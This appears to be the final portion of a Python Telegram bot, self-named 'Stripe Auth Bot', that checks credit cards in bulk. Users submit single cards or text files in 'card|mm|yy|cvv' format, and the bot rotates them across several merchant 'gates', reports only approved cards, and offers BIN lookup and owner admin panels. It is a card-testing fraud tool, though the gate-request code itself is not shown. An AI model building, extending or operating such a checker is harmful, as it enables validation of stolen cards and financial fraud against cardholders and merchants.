        f"👥 Users: {len(authorized_users)}\n"
        f"🚫 Banned: {len(banned_users)}\n"
        f"🔰 Gates: {alive}/{len(GATES)}\n"
        f"⏱ Uptime: {h}h {m}m\n━━━━━━━━━━━━━━━━━━━━</b>")


@bot.message_handler(commands=['broadcast'])
def broadcast_cmd(message):
    if not is_owner(message.from_user.id):
        return
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, "<b>⚠️ /broadcast your message</b>")
        return
    sent = failed = 0
    for u in authorized_users:
        try:
            bot.send_message(u, f"<b>📢 Broadcast:\n\n{parts[1]}</b>")
            sent += 1
        except:
            failed += 1
    bot.reply_to(message, f"<b>✅ Sent: {sent} | ❌ Failed: {failed}</b>")


@bot.message_handler(commands=['setdelay'])
def setdelay_cmd(message):
    global CHECK_DELAY
    if not is_owner(message.from_user.id):
        return
    parts = message.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(message, f"<b>⚠️ /setdelay 5\nCurrent: {CHECK_DELAY}s</b>")
        return
    try:
        CHECK_DELAY = max(1, min(60, int(parts[1])))
        bot.reply_to(message, f"<b>✅ Delay: {CHECK_DELAY}s</b>")
    except:
        bot.reply_to(message, "<b>⚠️ Number (1-60)</b>")


@bot.message_handler(commands=['setlimit'])
def setlimit_cmd(message):
    global MAX_LINES
    if not is_owner(message.from_user.id):
        return
    parts = message.text.strip().split()
    if len(parts) < 2:
        bot.reply_to(message, f"<b>⚠️ /setlimit 1000\nCurrent: {MAX_LINES}</b>")
        return
    try:
        MAX_LINES = max(10, int(parts[1]))
        bot.reply_to(message, f"<b>✅ Limit: {MAX_LINES}</b>")
    except:
        bot.reply_to(message, "<b>⚠️ Invalid number</b>")


# ═══════════════════════════════════════════════════════
#  CALLBACKS
# ═══════════════════════════════════════════════════════
@bot.callback_query_handler(func=lambda call: True)
def callback_handler(call):
    uid = call.from_user.id
    data = call.data

    if data in ('u8', 'x'):
        bot.answer_callback_query(call.id)
        return

    if data == "help_chk":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id,
            "<b>🔍 Single Check:\n\n<code>/chk 4632252037834913|09|26|870</code></b>")

    elif data == "help_file":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id,
            "<b>📂 File Check:\n\nSend a .txt file\nEach line: card|mm|yy|cvv\n\n📌 Round Robin across 4 gates\n📌 Only Approved shown</b>")

    elif data == "help_bin":
        bot.answer_callback_query(call.id)
        bot.send_message(call.message.chat.id,
            "<b>🏦 BIN Lookup:\n\n<code>/bin 463225</code></b>")

    elif data == "my_stats":
        bot.answer_callback_query(call.id)
        stats = user_stats.get(uid, {'checked': 0, 'approved': 0, 'declined': 0})
        bot.send_message(call.message.chat.id,
            f"<b>📊 Your Stats\n━━━━━━━━━━━━━━━━━━━━\n"
            f"🔍 Checked: {stats['checked']}\n"
            f"✅ Approved: {stats['approved']}\n"
            f"❌ Declined: {stats['declined']}\n━━━━━━━━━━━━━━━━━━━━</b>")

    elif data == "owner_panel":
        if not is_owner(uid):
            bot.answer_callback_query(call.id, "🚫 Owner only!", show_alert=True)
            return
        bot.answer_callback_query(call.id)
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("📊 Stats", callback_data="o_stats"),
            types.InlineKeyboardButton("🔰 Gates", callback_data="o_gates"),
            types.InlineKeyboardButton("👥 Users", callback_data="o_users"),
            types.InlineKeyboardButton("⚙️ Commands", callback_data="o_help"),
        )
        try:
            bot.edit_message_text("<b>👑 Owner Panel\n━━━━━━━━━━━━━━━━━━━━</b>",
                call.message.chat.id, call.message.message_id, reply_markup=markup)
        except:
            bot.send_message(call.message.chat.id, "<b>👑 Owner Panel</b>", reply_markup=markup)

    elif data == "o_stats":
        if not is_owner(uid):
            return
        bot.answer_callback_query(call.id)
        uptime = datetime.now() - bot_stats['start_time']
        h = int(uptime.total_seconds() // 3600)
        m = int((uptime.total_seconds() % 3600) // 60)
        alive = sum(1 for g in GATES if g['alive'])
        markup = types.InlineKeyboardMarkup()
        markup.add(types.InlineKeyboardButton("🔙 Back", callback_data="owner_panel"))
        try:
            bot.edit_message_text(
                f"<b>📊 Bot Stats\n━━━━━━━━━━━━━━━━━━━━\n"
                f"🔍 Total: {bot_stats['total_checked']}\n"
                f"✅ Approved: {bot_stats['total_approved']}\n"
                f"❌ Declined: {bot_stats['total_declined']}\n"
                f"👥 Users: {len(authorized_users)}\n"
                f"🔰 Gates: {alive}/{len(GATES)}\n"
                f"⏱ Uptime: {h}h {m}m\n━━━━━━━━━━━━━━━━━━━━</b>",
                call.message.chat.id, call.message.message_id, reply_markup=markup)
        except:
            pass

    elif data == "o_gates":
        if not is_owner(uid):
            return
        bot.answer_callback_query(call.id)
        text = "<b>🔰 Gates Status\n━━━━━━━━━━━━━━━━━━━━\n"
        for g in GATES:
            st = "🟢" if g['alive'] else "🔴"
            text += f"{st} {g['name']}\n   {g['site']} | Err: {g['errors']}\n"
        text += "━━━━━━━━━━━━━━━━━━━━</b>"
        markup = types.InlineKeyboardMarkup(row_width=2)
        markup.add(
            types.InlineKeyboardButton("🔄 Reset All", callback_data="o_reset"),
            types.InlineKeyboardButton("🔙 Back", callback_data="owner_panel"),
        )
        try:
            bot.edit_message_text(text, call.message.chat.id, call.message.message_id, reply_markup=markup)
        except:
            pass

    elif data == "o_reset":
        if not is_owner(uid):
            return
        for g in GATES:
            g['alive'] = True
            g['errors'] = 0
        bot.answer_callback_query(call.id, "✅ All gates reactivated!", show_alert=True)

    elif data == "o_users":
        if not is_owner(uid):
            return
        bot.answer_callback_query(call.id)
        ul = "\n".join([f"  • <code>{u}</code>" + (" 👑" if u == OWNER_ID else "") for u in authorized_users])
        bl = "\n".join([f"  • <code>{u}</code>" for u in banned_users]) if banned_users else "  None"
        markup = types.InlineKeyboardMarkup()
        markup.add(types.InlineKeyboardButton("🔙 Back", callback_data="owner_panel"))
        try:
            bot.edit_message_text(
                f"<b>👥 Authorized:\n{ul}\n\n🚫 Banned:\n{bl}\n━━━━━━━━━━━━━━━━━━━━</b>",
                call.message.chat.id, call.message.message_id, reply_markup=markup)
        except:
            pass

    elif data == "o_help":
        if not is_owner(uid):
            return
        bot.answer_callback_query(call.id)
        markup = types.InlineKeyboardMarkup()
        markup.add(types.InlineKeyboardButton("🔙 Back", callback_data="owner_panel"))
        try:
            bot.edit_message_text(
                "<b>⚙️ Owner Commands\n━━━━━━━━━━━━━━━━━━━━\n\n"
                "<code>/adduser ID</code> - Add user\n"
                "<code>/removeuser ID</code> - Remove user\n"
                "<code>/ban ID</code> - Ban user\n"
                "<code>/unban ID</code> - Unban user\n"
                "<code>/users</code> - List users\n"
                "<code>/stats</code> - Bot stats\n"
                "<code>/gate</code> - Gates status\n"
                "<code>/resetgate</code> - Reset all gates\n"
                "<code>/setdelay 5</code> - Set delay\n"
                "<code>/setlimit 1000</code> - Set file limit\n"
                "<code>/broadcast msg</code> - Broadcast\n━━━━━━━━━━━━━━━━━━━━</b>",
                call.message.chat.id, call.message.message_id, reply_markup=markup)
        except:
            pass

    elif data.startswith("stop_"):
        session_id = data[5:]  # Remove 'stop_' prefix
        if session_id in stopuser and stopuser[session_id]['status'] == 'start':
            stopuser[session_id]['status'] = 'stop'
            bot.answer_callback_query(call.id, "⏹ Stopping...", show_alert=True)
        else:
            bot.answer_callback_query(call.id, "No ongoing check.", show_alert=True)

    elif data == "stop":
        # Legacy support + /stop command for normal users
        user_id = str(uid)
        stopped = False
        for sid, sv in list(stopuser.items()):
            if sid.startswith(user_id) and sv['status'] == 'start':
                sv['status'] = 'stop'
                stopped = True
        if stopped:
            bot.answer_callback_query(call.id, "⏹ Stopping...", show_alert=True)
        else:
            bot.answer_callback_query(call.id, "No ongoing check.", show_alert=True)


# ═══════════════════════════════════════════════════════
#  RUN
# ═══════════════════════════════════════════════════════
if __name__ == '__main__':
    print("🍀 Stripe Auth Bot is running...")
    print(f"👑 Owner: {OWNER_ID}")
    print(f"🔰 Gates: {len(GATES)}")
    for g in GATES:
        print(f"   - {g['name']} ({g['site']})")
    print(f"🔄 Mode: Round Robin")
    print(f"⏱ Delay: {CHECK_DELAY}s")
    bot.infinity_polling(timeout=60, long_polling_timeout=60)
